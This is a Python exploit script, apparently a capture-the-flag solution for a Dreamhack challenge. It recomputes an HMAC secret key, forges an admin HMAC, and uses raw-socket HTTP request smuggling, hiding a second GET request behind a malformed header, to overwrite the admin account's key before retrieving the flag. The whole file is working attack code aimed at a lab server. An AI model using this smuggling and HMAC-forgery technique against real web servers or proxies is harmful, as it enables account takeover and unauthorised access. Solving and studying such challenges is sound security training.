import socket
import hmac
from hashlib import sha256
from base64 import b64encode, b64decode
import requests
from urllib.parse import quote

host = 'host3.dreamhack.games'
port = 22316

# produce identical effective hmac key
original = b64decode("RGF1bnRsZXNzIE9ic2VydmFudCBUcmFucXVpbCBIYWxsb3dlZCBBcmNhZGlhbiBDZWxlc3RpYWwgS25vd2xlZGdl")

normalised = sha256(original).digest()

secret_key = b64encode(normalised).decode()

admin_hmac = hmac.new(b64decode(secret_key), b'admin', sha256).hexdigest()

print('> Secret key:', secret_key)
print("> Admin HMAC:", admin_hmac)

# http request smuggling
payload = ''.join([
    f'GET /api/v1/user/update?username=admin&secret_key={quote(secret_key)}&key=secret&value=0 HTTP/1.1\r\n',
    f'Host: {host}\r\n',
    '\r\n'
])

body = ''.join([
    f"GET /create HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Test: a\n"
    f"Content-Length: {len(payload)}\r\n"
    f"\r\n",
    payload
]).encode()

s = socket.socket()
s.connect((host, port))
s.send(body)

resp = s.recv(4096)
s.close()

print("> Smuggled admin update")

# get flag
res = requests.get(f'http://{host}:{port}/api/v2/user/get', params={
    'hmac': admin_hmac
})

flag = res.json()['message']
print("Flag:", flag)